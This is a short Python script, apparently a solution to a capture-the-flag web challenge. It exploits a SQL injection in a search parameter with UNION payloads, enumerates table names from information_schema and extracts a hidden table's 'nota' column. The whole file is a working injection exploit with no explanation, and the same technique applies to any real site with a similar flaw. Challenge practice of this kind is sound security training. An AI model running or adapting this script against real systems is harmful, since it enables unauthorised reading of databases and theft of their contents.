#!/usr/bin/env python3
"""Uso: python3 solve.py http://direccion-del-reto"""
import html
import re
import sys
import urllib.parse
import urllib.request

base = sys.argv[1].rstrip("/")


def query(sql):
    """Return the first column of a UNION query that shares the search's three columns."""
    text = f"no-existe' UNION {sql} -- "
    page = urllib.request.urlopen(f"{base}/?q={urllib.parse.quote(text)}", timeout=15).read().decode()
    return [html.unescape(v) for v in re.findall(r"<tr><td>(.*?)</td>", page)]


tables = query("SELECT table_name, '', 0 FROM information_schema.tables WHERE table_schema = 'public'")
secret = next(t for t in tables if t != "books")
print(query(f"SELECT nota, '', 0 FROM {secret}")[0])
